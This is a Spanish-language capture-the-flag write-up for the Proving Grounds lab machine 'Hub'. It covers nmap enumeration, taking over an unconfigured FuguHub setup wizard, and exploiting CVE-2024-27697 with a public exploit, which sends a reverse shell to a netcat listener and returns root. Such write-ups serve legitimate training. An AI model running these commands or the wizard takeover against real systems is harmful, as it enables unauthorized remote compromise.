---
icon: linux
---

# Hub

### Resumen

#### Detalles

| Campo                 | Detalle                |
| --------------------- | ---------------------- |
| **Nombre**            | Hub                    |
| **Sistema Operativo** | Linux                  |
| **Plataforma**        | OffSec Proving Grounds |
| **Fecha**             | 16/11/2026             |
| **IP Objetivo**       | 192.168.131.25         |

#### Executive Summary

La máquina **Hub** es un servidor Linux que expone una instancia de **FuguHub** sin configurar en el puerto `8082`. El asistente de configuración inicial seguía siendo accesible sin autenticación, lo que permitió crear una cuenta de administrador propia y tomar el control del panel.

Con esa cuenta se explotó **CVE-2024-27697**, una ejecución remota de comandos autenticada que abusa de la página About del panel de administración para ejecutar un script arbitrario.

El exploit devolvió la reverse shell directamente como **root**, por lo que no hizo falta ninguna escalada de privilegios posterior.

**Impacto:** compromiso total del servidor, incluyendo acceso como root, debido a un asistente de configuración expuesto sin autenticación y a una versión de FuguHub vulnerable a ejecución remota de comandos corriendo con privilegios máximos.

#### Técnicas

* Setup Wizard Abuse (FuguHub Config-Wizard exposed)
* FuguHub Abuse (CVE-2024-27697)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering

```bash
> sudo nmap -sS -Pn -n -vv --min-rate 5000 -p- 192.168.131.25
```

Detección de servicios y versiones de los puertos descubiertos

```bash
> nmap -sCV -Pn -n -v -p22,80,8082,9999 192.168.131.25 -oG allServices
```

```
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
80/tcp   open  http       nginx 1.18.0
|_http-title: 403 Forbidden
8082/tcp open  http       Barracuda Embedded Web Server
|_http-title: Home
|_http-server-header: BarracudaServer.com (Posix)
| http-webdav-scan: 
|   Allowed Methods: OPTIONS, GET, HEAD, PROPFIND, PATCH, POST, PUT, COPY, DELETE, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK
|_  Server Type: BarracudaServer.com (Posix)
9999/tcp open  ssl/abyss?
| ssl-cert: Subject: commonName=FuguHub/stateOrProvinceName=California/countryName=US
| Subject Alternative Name: DNS:FuguHub, DNS:FuguHub.local, DNS:localhost
|_Issuer: commonName=Real Time Logic Root CA/organizationName=Real Time Logic LLC/countryName=US
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

| Puerto   | Servicio   | Versión                                       |
| -------- | ---------- | --------------------------------------------- |
| 22/tcp   | ssh        | OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0) |
| 80/tcp   | http       | nginx 1.18.0                                  |
| 8082/tcp | http       | Barracuda Embedded Web Server                 |
| 9999/tcp | ssl/abyss? | -                                             |

El certificado TLS del puerto 9999 está emitido para `FuguHub` por Real Time Logic, el fabricante de la aplicación. El puerto 80 devuelve un 403 y el 9999 sirve la misma aplicación que el 8082 pero sobre HTTPS, así que la enumeración se centró en el 8082.

#### Enumeration

##### Web

* El puerto 8082 sirve una instancia de **FuguHub** que todavía no había sido configurada, por lo que el asistente de configuración inicial `Config-Wizard/wizard/SetAdmin.lsp` era accesible sin autenticación.

<figure><img src="../../../.gitbook/assets/Pagina Set Administrator Account del asistente de configuracion de FuguHub.png" alt="Pagina Set Administrator Account del asistente de configuracion de FuguHub"><figcaption><p>El asistente de configuracion permite fijar la cuenta de administrador sin autenticacion</p></figcaption></figure>

**Resultado:** Cualquiera que llegue antes que el administrador legítimo puede fijar las credenciales del panel.

### Explotación

#### Foothold

* **Vulnerabilidad:** Setup Wizard Abuse (el asistente de configuración de **FuguHub** seguía accesible sin autenticación) > Authenticated RCE en **FuguHub 8.4** (CVE-2024-27697)
* **Exploit:** <a href="https://github.com/SanjinDedic/FuguHub-8.4-Authenticated-RCE-CVE-2024-27697" target="_blank">https://github.com/SanjinDedic/FuguHub-8.4-Authenticated-RCE-CVE-2024-27697</a>
* **Procedimiento:**

1. **Se crea la cuenta de administrador**: Se rellena el formulario del asistente con credenciales propias, ya que el servidor acepta al primero que lo configure.

```
E-Mail:          test@test.com
Admin username:  test
Password:        test123
```

<figure><img src="../../../.gitbook/assets/Mensaje Administrator Account Saved tras enviar el formulario.png" alt="Mensaje Administrator Account Saved tras enviar el formulario"><figcaption><p>El servidor confirma que la cuenta de administrador ha quedado guardada</p></figcaption></figure>

_Credenciales creadas:_ `test:test123`

2. **Se accede al panel**: Se inicia sesión con la cuenta recién creada.

<figure><img src="../../../.gitbook/assets/Formulario de login de FuguHub con el usuario test.png" alt="Formulario de login de FuguHub con el usuario test"><figcaption><p>Inicio de sesion en el panel con las credenciales creadas</p></figcaption></figure>

Se obtuvo acceso al panel de administración como: `test`

3. **Se descarga y configura el exploit**: El script necesita las credenciales del panel, que se fijan en el bloque de variables de la cabecera.

```bash
> git clone https://github.com/SanjinDedic/FuguHub-8.4-Authenticated-RCE-CVE-2024-27697
```

```python
# User-defined settings
username = 'test'
password = 'test123'
email = 'test@test.com'
```

<figure><img src="../../../.gitbook/assets/Codigo del exploit.py con el bloque de variables de usuario resaltado.png" alt="Codigo del exploit.py con el bloque de variables de usuario resaltado"><figcaption><p>El exploit de CVE-2024-27697 con las credenciales del panel configuradas</p></figcaption></figure>

4. **Se ejecuta el exploit**: Se deja un listener en la máquina atacante y se lanza el script contra el puerto 8082.

```bash
# Máquina atacante
> rlwrap -Acr netcat -lvnp 9401
```

```bash
# Máquina atacante
> python3 exploit.py -r 192.168.131.25 -rp 8082 -l 192.168.45.201 -p 9401
```

<figure><img src="../../../.gitbook/assets/Listener de netcat recibiendo la conexion y salida del comando id con uid 0.png" alt="Listener de netcat recibiendo la conexion y salida del comando id con uid 0"><figcaption><p>La reverse shell llega directamente con UID 0</p></figcaption></figure>

Se obtuvo una shell como: `root`

* **Evidencia:** shell como `root` (captura del paso 4)

#### Privesc

No fue necesaria. El servicio FuguHub se ejecuta con privilegios de `root`, así que la reverse shell que devuelve el exploit ya llega con UID 0.

* **Evidencia:** (`proof.txt`)

<figure><img src="../../../.gitbook/assets/Contenido del archivo proof.txt leido como root (1).png" alt="Contenido del archivo proof.txt leido como root"><figcaption><p>Lectura de la flag proof.txt desde la cuenta de root</p></figcaption></figure>

#### Notes

* La IP objetivo durante la resolución fue `192.168.131.25` y la IP de la VPN del atacante `192.168.45.201`. Ambas cambian al reiniciar la máquina, así que hay que actualizar los parámetros `-r` y `-l` del exploit.
* El enlace "secure connection" del formulario de login lleva al puerto 9999, que es la misma aplicación FuguHub servida sobre HTTPS.
* El propio exploit contempla crear la cuenta de administrador si todavía no existe, así que el paso manual desde el navegador se puede saltar. Aun así conviene comprobar primero el asistente, porque si la máquina ya estuviera configurada el resto de la cadena no sería aplicable.
